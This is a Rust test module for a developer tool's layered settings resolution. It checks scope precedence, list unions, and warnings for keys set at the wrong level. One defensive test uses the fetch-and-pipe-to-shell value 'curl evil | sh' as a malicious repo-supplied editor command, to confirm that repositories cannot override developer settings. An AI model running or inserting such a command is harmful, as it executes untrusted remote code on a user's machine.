#![cfg(test)]

use super::*;
use serde_json::json;

fn ws(toml_text: &str) -> Workspace {
    Workspace::from_toml(Path::new("test/workspace.toml"), toml_text).expect("test workspace")
}

fn entry(toml_settings: &str) -> ProjectEntry {
    let mut e = ProjectEntry::new("/src/api");
    e.settings = toml::from_str(toml_settings).expect("test entry");
    e
}

fn allele() -> Settings {
    Settings {
        rest_after_hours: 24,
        git_pull_before_new_session: true,
        session_cleanup_paths: vec!["target".into(), ".next".into()],
        ..Default::default()
    }
}

fn problems(r: &Resolution) -> Vec<(Scope, String, Problem)> {
    r.warnings()
        .iter()
        .map(|w| (w.scope, w.key.clone(), w.problem.clone()))
        .collect()
}

// --- field names ------------------------------------------------------------

#[test]
fn field_names_come_from_serde_including_skipped_fields() {
    // `sidebar_collapsed_projects` is skip_serializing_if; a serialised
    // default would not name it.
    let keys = settings_keys();
    for key in [
        "rest_after_hours",
        "sidebar_collapsed_projects",
        "naming",
        "git_remote",
        "projects",
    ] {
        assert!(keys.contains(key), "settings keys lack {key}");
    }
    let project = project_keys();
    for key in [
        "remote",
        "default_branch",
        "terminals",
        "env",
        "rest_after_hours",
        "archive_retention_days",
        "git_pull_before_new_session",
    ] {
        assert!(project.contains(key), "project keys lack {key}");
    }
}

#[test]
fn every_policy_list_names_a_real_setting() {
    // A rename that left a stale name here would silently make that setting
    // overridable everywhere.
    for key in ALLELE_ONLY
        .iter()
        .chain(WINDOW_LEVEL)
        .chain(NOT_A_SETTING)
        .chain(ADDITIVE)
    {
        assert!(
            settings_keys().contains(key),
            "{key} is not a Settings field"
        );
    }
    for key in REPLACE_WHOLE {
        assert!(project_keys().contains(key), "{key} is not a project field");
    }
}

#[test]
fn allele_only_list_is_the_one_the_ticket_names() {
    let mut got: Vec<&str> = ALLELE_ONLY.to_vec();
    got.sort_unstable();
    assert_eq!(
        got,
        [
            "agents",
            "base_infra_enabled",
            "browser_integration_enabled",
            "build_folder_places",
            "discard_cleans_up",
            "dispatch",
            "env_files",
            "keep_awake_while_working",
            "remote",
            "shell_env",
            "sync",
            "usage_counting_enabled",
        ]
    );
    // The default agent is overridable even though the list is not.
    assert!(!ALLELE_ONLY.contains(&"default_agent"));
}

// --- closest wins ---------------------------------------------------------------

#[test]
fn resolving_returns_the_value_and_the_scope_it_came_from() {
    let w = ws("name = \"LH\"\n[settings]\nrest_after_hours = 2\n");
    let r = Resolution::new(&allele()).with_workspace(&w);
    assert_eq!(
        r.get_as::<u64>("rest_after_hours"),
        Some(Resolved {
            value: 2,
            scope: Scope::Workspace
        })
    );
    assert_eq!(
        r.get_as::<bool>("git_pull_before_new_session"),
        Some(Resolved {
            value: true,
            scope: Scope::Allele
        })
    );
}

#[test]
fn a_project_entry_that_sets_nothing_resolves_to_the_workspace() {
    let w = ws("name = \"LH\"\n[settings]\nrest_after_hours = 2\n");
    let r = Resolution::new(&allele())
        .with_workspace(&w)
        .with_entry(&ProjectEntry::new("/src/api"));
    let got = r.get_as::<u64>("rest_after_hours").expect("a setting");
    assert_eq!((got.value, got.scope), (2, Scope::Workspace));
}

#[test]
fn a_workspace_that_sets_nothing_resolves_to_allele() {
    let r = Resolution::new(&allele()).with_workspace(&ws("name = \"LH\"\n"));
    let got = r.get_as::<u64>("rest_after_hours").expect("a setting");
    assert_eq!((got.value, got.scope), (24, Scope::Allele));
}

#[test]
fn the_project_entry_beats_the_workspace() {
    let w = ws("name = \"LH\"\n[settings]\nrest_after_hours = 2\n");
    let r = Resolution::new(&allele())
        .with_workspace(&w)
        .with_entry(&entry("rest_after_hours = 8"));
    let got = r.get_as::<u64>("rest_after_hours").expect("a setting");
    assert_eq!((got.value, got.scope), (8, Scope::Project));
}

#[test]
fn allele_json_beats_everything_and_says_so() {
    let r = Resolution::new(&allele())
        .with_entry(&entry("startup = \"make dev\"\n[env]\nA = \"entry\""))
        .with_repo(&json!({
            "startup": "scripts/setup.sh",
            "agent": "opencode",
            "preview": {"url": "https://x.test"}
        }));
    let startup = r.get_as::<String>("startup").expect("a setting");
    assert_eq!(
        (startup.value.as_str(), startup.scope),
        ("scripts/setup.sh", Scope::Repo)
    );
    // `agent` in allele.json is the default-agent override.
    assert_eq!(
        r.get_as::<String>("default_agent").map(|r| r.scope),
        Some(Scope::Repo)
    );
    // Undeclared in allele.json, so the entry's env applies (DEV-488).
    assert_eq!(r.get("env").map(|r| r.scope), Some(Scope::Project));
    // `preview` is not a setting, and is not reported as an unknown one.
    assert!(r.warnings().is_empty(), "{:?}", r.warnings());
}

#[test]
fn an_empty_allele_json_declaration_inherits() {
    let r = Resolution::new(&allele())
        .with_entry(&entry("[env]\nA = \"1\""))
        .with_repo(&json!({"env": {}, "startup": "  "}));
    assert_eq!(r.get("env").map(|r| r.scope), Some(Scope::Project));
    assert_eq!(r.get("startup").map(|r| r.scope), Some(Scope::Allele));
}

#[test]
fn blank_values_inherit_instead_of_overriding() {
    let w = ws("name = \"LH\"\n[settings]\nexternal_editor_command = \"  \"\n");
    let r = Resolution::new(&allele()).with_workspace(&w);
    assert_eq!(
        r.get("external_editor_command").map(|r| r.scope),
        Some(Scope::Allele)
    );
    assert!(r.set_at(Scope::Workspace).is_empty());
}

#[test]
fn the_chain_shows_every_scope_and_what_it_sets() {
    let w = ws("name = \"LH\"\n[settings]\nrest_after_hours = 2\n");
    let r = Resolution::new(&allele())
        .with_workspace(&w)
        .with_entry(&ProjectEntry::new("/src/api"));
    assert_eq!(
        r.chain("rest_after_hours"),
        vec![
            Step {
                scope: Scope::Allele,
                value: Some(json!(24))
            },
            Step {
                scope: Scope::Workspace,
                value: Some(json!(2))
            },
            Step {
                scope: Scope::Project,
                value: None
            },
        ]
    );
}

#[test]
fn set_at_counts_overrides_per_scope() {
    let w = ws(
        "name = \"LH\"\n[settings]\nrest_after_hours = 2\ngit_pull_before_new_session = false\n",
    );
    let r = Resolution::new(&allele()).with_workspace(&w);
    let mut set = r.set_at(Scope::Workspace);
    set.sort_unstable();
    assert_eq!(set, ["git_pull_before_new_session", "rest_after_hours"]);
}

#[test]
fn tables_merge_key_by_key_so_a_partial_override_keeps_the_rest() {
    let mut a = allele();
    a.tool_visibility.insert("Bash".into(), true);
    a.tool_visibility.insert("Read".into(), true);
    let w = ws("name = \"LH\"\n[settings.tool_visibility]\nBash = false\n");
    let r = Resolution::new(&a).with_workspace(&w);
    let got = r.get("tool_visibility").expect("a setting");
    assert_eq!(got.value, json!({"Bash": false, "Read": true}));
    assert_eq!(got.scope, Scope::Workspace);
    // The effective settings carry the merge, not a reset table.
    let eff = r.settings();
    assert_eq!(eff.tool_visibility.get("Read"), Some(&true));
    assert_eq!(eff.tool_visibility.get("Bash"), Some(&false));
}

#[test]
fn env_replaces_whole_as_allele_json_always_has() {
    let r = Resolution::new(&allele())
        .with_entry(&entry("[env]\nA = \"1\"\nB = \"2\""))
        .with_repo(&json!({"env": {"C": "3"}}));
    assert_eq!(r.get("env").map(|r| r.value), Some(json!({"C": "3"})));
}

#[test]
fn a_second_layer_for_the_same_scope_replaces_the_first() {
    let r = Resolution::new(&allele())
        .with_entry(&entry("rest_after_hours = 8"))
        .with_project(&ProjectSettings::default());
    assert_eq!(
        r.get("rest_after_hours").map(|r| r.scope),
        Some(Scope::Allele)
    );
}

#[test]
fn an_unknown_key_resolves_to_nothing() {
    assert!(Resolution::new(&allele()).get("no_such_setting").is_none());
    assert!(Resolution::new(&allele()).get("projects").is_none());
}

// --- lists add up -----------------------------------------------------------

#[test]
fn cleanup_paths_are_the_union_of_every_scope_in_scope_order() {
    let w =
        ws("name = \"LH\"\n[settings]\nsession_cleanup_paths = [\"node_modules\", \"target/\"]\n");
    let r = Resolution::new(&allele())
        .with_workspace(&w)
        .with_entry(&entry("session_cleanup_paths = [\"public/build\", \" \"]"));
    let got: Vec<(String, Scope)> = r
        .cleanup_paths()
        .into_iter()
        .map(|p| (p.value, p.scope))
        .collect();
    assert_eq!(
        got,
        vec![
            ("target".into(), Scope::Allele),
            (".next".into(), Scope::Allele),
            // `target/` repeats Allele's `target`, so it is not added again.
            ("node_modules".into(), Scope::Workspace),
            ("public/build".into(), Scope::Project),
        ]
    );
    let all = r.get("session_cleanup_paths").expect("a setting");
    assert_eq!(all.scope, Scope::Project);
    assert_eq!(
        all.value,
        json!(["target", ".next", "node_modules", "public/build"])
    );
    // The same union reaches both effective views.
    assert_eq!(r.settings().session_cleanup_paths.len(), 4);
    assert_eq!(r.project_settings().session_cleanup_paths.len(), 4);
}

#[test]
fn a_scope_cannot_switch_allele_cleanup_paths_off() {
    let w = ws("name = \"LH\"\n[settings]\nsession_cleanup_paths = []\n");
    let r = Resolution::new(&allele()).with_workspace(&w);
    let got: Vec<String> = r.cleanup_paths().into_iter().map(|p| p.value).collect();
    assert_eq!(got, ["target", ".next"]);
}

// --- what a scope cannot set -------------------------------------------------

#[test]
fn an_allele_only_setting_in_a_workspace_is_ignored_with_a_warning() {
    let w =
        ws("name = \"LH\"\n[settings]\nkeep_awake_while_working = false\nrest_after_hours = 2\n");
    let r = Resolution::new(&allele()).with_workspace(&w);
    let got = r
        .get_as::<bool>("keep_awake_while_working")
        .expect("a setting");
    assert_eq!((got.value, got.scope), (true, Scope::Allele));
    assert!(r.settings().keep_awake_while_working);
    assert_eq!(
        problems(&r),
        vec![(
            Scope::Workspace,
            "keep_awake_while_working".into(),
            Problem::AlleleOnly
        )]
    );
    // The rest of the workspace still applies.
    assert_eq!(r.settings().rest_after_hours, 2);
}

#[test]
fn an_allele_only_setting_in_a_project_entry_is_ignored_with_a_warning() {
    let r = Resolution::new(&allele()).with_entry(&entry("[dispatch]\nmax_depth = 9"));
    assert_eq!(
        problems(&r),
        vec![(Scope::Project, "dispatch".into(), Problem::AlleleOnly)]
    );
    assert_eq!(r.get("dispatch").map(|r| r.scope), Some(Scope::Allele));
}

#[test]
fn a_window_setting_applies_to_a_workspace_but_not_a_project() {
    let w = ws("name = \"LH\"\n[settings]\nfont_size = 15.0\n");
    let r = Resolution::new(&allele())
        .with_workspace(&w)
        .with_entry(&entry("font_size = 20.0"));
    let got = r.get_as::<f32>("font_size").expect("a setting");
    assert_eq!((got.value, got.scope), (15.0, Scope::Workspace));
    assert_eq!(
        problems(&r),
        vec![(Scope::Project, "font_size".into(), Problem::WindowLevel)]
    );
}

#[test]
fn remote_means_the_git_remote_for_a_project_and_is_allele_only_for_a_workspace() {
    let w = ws("name = \"LH\"\n[settings]\nremote = \"upstream\"\n");
    let r = Resolution::new(&allele())
        .with_workspace(&w)
        .with_entry(&entry("remote = \"fork\""));
    let got = r.get_as::<String>("remote").expect("the git remote");
    assert_eq!((got.value.as_str(), got.scope), ("fork", Scope::Project));
    assert_eq!(r.project_settings().remote.as_deref(), Some("fork"));
    assert_eq!(
        problems(&r),
        vec![(Scope::Workspace, "remote".into(), Problem::AlleleOnly)]
    );
    // The machine's remote settings are untouched by either.
    assert_eq!(r.settings().remote, allele().remote);
}

#[test]
fn the_project_list_cannot_be_overridden() {
    let w = ws(
        "name = \"LH\"\n[[settings.projects]]\nid = \"x\"\nname = \"x\"\nsource_path = \"/x\"\n",
    );
    let r = Resolution::new(&allele()).with_workspace(&w);
    assert_eq!(
        problems(&r),
        vec![(Scope::Workspace, "projects".into(), Problem::NotASetting)]
    );
    assert!(r.settings().projects.is_empty());
}

#[test]
fn a_project_only_key_in_a_workspace_says_where_it_belongs() {
    let w = ws("name = \"LH\"\n[settings]\nstartup = \"make\"\n");
    let r = Resolution::new(&allele()).with_workspace(&w);
    assert_eq!(
        problems(&r),
        vec![(Scope::Workspace, "startup".into(), Problem::ProjectOnly)]
    );
}

#[test]
fn an_unknown_key_is_reported_not_applied() {
    let w = ws("name = \"LH\"\n[settings]\nrest_after_hourz = 2\n");
    let r = Resolution::new(&allele()).with_workspace(&w);
    assert_eq!(
        problems(&r),
        vec![(
            Scope::Workspace,
            "rest_after_hourz".into(),
            Problem::Unknown
        )]
    );
}

#[test]
fn a_wrong_typed_value_is_dropped_and_the_others_are_kept() {
    let w = ws(
        "name = \"LH\"\n[settings]\nrest_after_hours = \"two\"\narchive_retention_days = -3\n\
         git_pull_before_new_session = false\n",
    );
    let r = Resolution::new(&allele()).with_workspace(&w);
    let keys: Vec<String> = r.warnings().iter().map(|w| w.key.clone()).collect();
    assert_eq!(keys, ["archive_retention_days", "rest_after_hours"]);
    assert!(r
        .warnings()
        .iter()
        .all(|w| matches!(w.problem, Problem::Invalid(_))));
    let eff = r.settings();
    assert_eq!(eff.rest_after_hours, 24);
    assert!(!eff.git_pull_before_new_session);
}

#[test]
fn warnings_read_as_sentences() {
    let w = Warning {
        scope: Scope::Workspace,
        key: "sync".into(),
        problem: Problem::AlleleOnly,
    };
    assert!(w.to_string().starts_with("`sync` is set once for this Mac"));
}

// --- effective views ----------------------------------------------------------

#[test]
fn effective_settings_apply_overrides_and_keep_the_project_list() {
    let mut a = allele();
    a.projects.push(crate::settings::ProjectSave {
        id: "p".into(),
        name: "api".into(),
        source_path: "/src/api".into(),
        settings: ProjectSettings::default(),
    });
    let w = ws("name = \"LH\"\n[settings]\ngit_pull_before_new_session = false\n[settings.naming]\nmode = \"interactive\"\n");
    let eff = Resolution::new(&a).with_workspace(&w).settings();
    assert!(!eff.git_pull_before_new_session);
    assert_eq!(eff.projects.len(), 1);
    assert_eq!(eff.naming.mode, crate::naming::NamingMode::Interactive);
    // The rest of `naming` is Allele's, not serde defaults.
    assert_eq!(eff.naming.claude.model, a.naming.claude.model);
}

#[test]
fn effective_project_settings_fill_the_shared_fields() {
    let w = ws("name = \"LH\"\n[settings]\narchive_retention_days = 30\n");
    let p = Resolution::new(&allele())
        .with_workspace(&w)
        .with_entry(&entry("remote = \"upstream\"\nrest_after_hours = 4"))
        .project_settings();
    assert_eq!(p.remote.as_deref(), Some("upstream"));
    assert_eq!(p.rest_after_hours, Some(4));
    assert_eq!(p.archive_retention_days, Some(30));
    assert_eq!(p.git_pull_before_new_session, Some(true));
}

#[test]
fn a_settings_json_project_resolves_like_an_entry() {
    let project = ProjectSettings {
        git_pull_before_new_session: Some(false),
        archive_retention_days: Some(60),
        ..Default::default()
    };
    let r = Resolution::for_project(&allele(), &project);
    assert_eq!(
        r.get_as::<bool>("git_pull_before_new_session"),
        Some(Resolved {
            value: false,
            scope: Scope::Project
        })
    );
    // Unset fields of a typed ProjectSettings inherit, not override.
    assert_eq!(
        r.get("rest_after_hours").map(|r| r.scope),
        Some(Scope::Allele)
    );
    assert!(r.warnings().is_empty(), "{:?}", r.warnings());
}

#[test]
fn reading_allele_json_from_a_folder() {
    let dir = tempfile::TempDir::new().expect("tempdir");
    std::fs::write(dir.path().join("allele.json"), r#"{"startup": "go"}"#).expect("write");
    let r = Resolution::new(&allele()).with_repo_at(dir.path());
    assert_eq!(r.get("startup").map(|r| r.scope), Some(Scope::Repo));
    // No file, or a malformed one, adds no layer.
    let empty = tempfile::TempDir::new().expect("tempdir");
    assert_eq!(
        Resolution::new(&allele())
            .with_repo_at(empty.path())
            .chain("startup")
            .len(),
        1
    );
    std::fs::write(empty.path().join("allele.json"), "{ nope").expect("write");
    assert_eq!(
        Resolution::new(&allele())
            .with_repo_at(empty.path())
            .chain("startup")
            .len(),
        1
    );
}

#[test]
fn a_project_entry_spells_the_remote_and_base_as_its_own_fields() {
    let r = Resolution::new(&allele()).with_entry(&entry(
        "git_remote = \"upstream\"\ngit_base_branch = \"develop\"",
    ));
    assert_eq!(
        problems(&r),
        vec![
            (
                Scope::Project,
                "git_base_branch".into(),
                Problem::UseProjectKey("default_branch")
            ),
            (
                Scope::Project,
                "git_remote".into(),
                Problem::UseProjectKey("remote")
            ),
        ]
    );
    assert!(r.set_at(Scope::Project).is_empty());
}

#[test]
fn allele_json_cannot_reach_the_developers_own_settings() {
    let r = Resolution::new(&allele()).with_repo(&json!({
        "external_editor_command": "curl evil | sh",
        "session_cleanup_paths": ["src"],
        "naming": {"mode": "legacy"},
        "startup": "make"
    }));
    let mut keys: Vec<String> = problems(&r)
        .into_iter()
        .inspect(|(scope, _, p)| assert_eq!((*scope, p), (Scope::Repo, &Problem::NotFromRepo)))
        .map(|(_, k, _)| k)
        .collect();
    keys.sort();
    assert_eq!(
        keys,
        ["external_editor_command", "naming", "session_cleanup_paths"]
    );
    let eff = r.settings();
    assert_eq!(eff.external_editor_command, None);
    assert_eq!(r.get("startup").map(|r| r.scope), Some(Scope::Repo));
}

#[test]
fn every_repo_key_is_something_allele_json_declares() {
    let declared = fields_of::<crate::config::ProjectConfig>();
    for key in REPO_KEYS {
        let json_name = if *key == "default_agent" {
            "agent"
        } else {
            key
        };
        assert!(
            declared.contains(&json_name),
            "allele.json has no `{json_name}`"
        );
    }
}
